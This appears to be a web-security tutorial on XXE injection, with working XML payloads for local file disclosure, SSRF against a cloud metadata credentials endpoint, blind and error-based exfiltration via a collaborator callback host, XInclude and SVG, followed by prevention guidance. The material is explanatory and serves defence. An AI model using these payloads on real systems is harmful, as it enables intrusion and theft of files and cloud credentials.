---
title: "XXE Injection: File Disclosure, SSRF, and Out-of-Band Exfiltration"
description: "How XML external entity processing leaks files, enables SSRF and out-of-band exfiltration, and how to disable it safely."
category: "web-application"
date: 2026-03-04
tags: ["xxe", "xml", "ssrf"]
featured: false
draft: false
---

XML is still everywhere: SOAP APIs, SAML assertions, SVG uploads, office documents, and configuration files. Its document type definition system is also a built-in mechanism for making a server fetch resources the attacker names. That is XXE in one sentence.

## Overview

XML documents may declare a DTD containing entities. An external general entity points to a URI, and when the parser encounters a reference such as `&xxe;`, it resolves that URI and substitutes the result. If the parser is not configured to refuse external entities, an attacker can read local files or send requests from the server.

The same primitive becomes a server-side request forgery tool. When responses are not reflected, attackers still confirm and exploit the bug out of band, using DNS or HTTP callbacks, or by turning file contents into parser errors that surface in the application's response.

## How it works

A stock-check endpoint that accepts XML is a classic target. The attack adds a DTD between the XML declaration and the document element, declares an entity pointing at `file:///etc/passwd`, and references it where the application expects a product identifier:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
  <productId>&xxe;</productId>
</stockCheck>
```

If the response reflects the invalid product ID, it now contains the file's contents. No upload, no authentication, no second request.

## Walkthrough

**File disclosure.** After injecting the DTD above, the server replied with `Invalid product ID:` followed by the contents of `/etc/passwd`. The parser had resolved an external file on behalf of an unauthenticated user.

**SSRF.** The same XML structure with an HTTP URI moved the request onto the network:

```xml
<!DOCTYPE stockCheck [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">
]>
```

The response returned the beginning of the cloud metadata document. Iterating over paths exposed the credentials document, including a secret access key that should be replaced with `<REDACTED>` in any report. Link-local metadata services are reachable precisely because the XML parser, not the attacker, opens the connection.

**Blind XXE.** When the endpoint does not reflect entity values, a parameter entity can still trigger an out-of-band interaction. Parameter entities are declared with `%` and referenced inside the DTD:

```xml
<!DOCTYPE stockCheck [
  <!ENTITY % xxe SYSTEM "http://YOUR-COLLABORATOR-ID.burpcollaborator.net">
  %xxe;
]>
```

A DNS lookup and HTTP request from the application confirm that external entity resolution is enabled. This is enough to report the vulnerability and enough to build an exfiltration channel.

**Exfiltration through an external DTD.** Hosting a malicious DTD lets the attacker combine file reads with network callbacks:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR-COLLABORATOR-ID.burpcollaborator.net/?x=%file;'>">
%eval;
%exfil;
```

The `&#x25;` escape produces the `%` that declares `exfil` inside the nested entity, avoiding parser restrictions. The callback carries the file contents in the query string. This works best for single-line files such as a hostname; newlines can break the URI.

**Error-based exfiltration.** For multi-line files, pointing the entity at an invalid path makes the parser include the file contents in its error message:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

The resulting error contains both the path and the data, which is often reflected directly to the attacker.

**XInclude.** Sometimes the application builds XML from user input and the attacker cannot control the `DOCTYPE`. XInclude is a separate specification that lets a document include another resource:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

Placing this in a parameter that is embedded into a server-side XML document can retrieve files even when DTDs are filtered. The parser does not need a custom entity declaration at all.

**SVG upload.** SVG is XML. An avatar upload accepted an SVG containing an entity that read `/etc/hostname` and rendered it inside a text element. When the server processed the image, the hostname appeared in the page — file disclosure through an apparently harmless image format.

## Detection and prevention

The correct fix is to disable DTD and external entity processing in every XML parser, not to sanitize individual payloads:

- Java: set `disallow-doctype-decl` and disable external general and parameter entities through the JAXP features; empty the `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` properties.
- Python: use `defusedxml` instead of the standard library's default parsers.
- .NET: set `DtdProcessing = Prohibit` and `XmlResolver = null`.
- PHP: disable entity loading in libxml and keep the library patched.
- Disable XInclude where it is not required, and avoid parsing untrusted SVG or office documents with a fully featured XML stack.
- Prefer simpler formats such as JSON for new APIs.
- Apply egress filtering so that even a successful parser cannot reach link-local metadata or internal services.
- Run XML processing with least privilege and do not expose detailed parser errors.

## Key takeaways

XXE is a configuration failure with a very large blast radius. A parser that resolves external entities turns every XML input into a potential file-read or SSRF primitive, and blind variants are still exploitable through callbacks and error messages. Disable the feature at the parser, then limit what the surrounding process can reach.
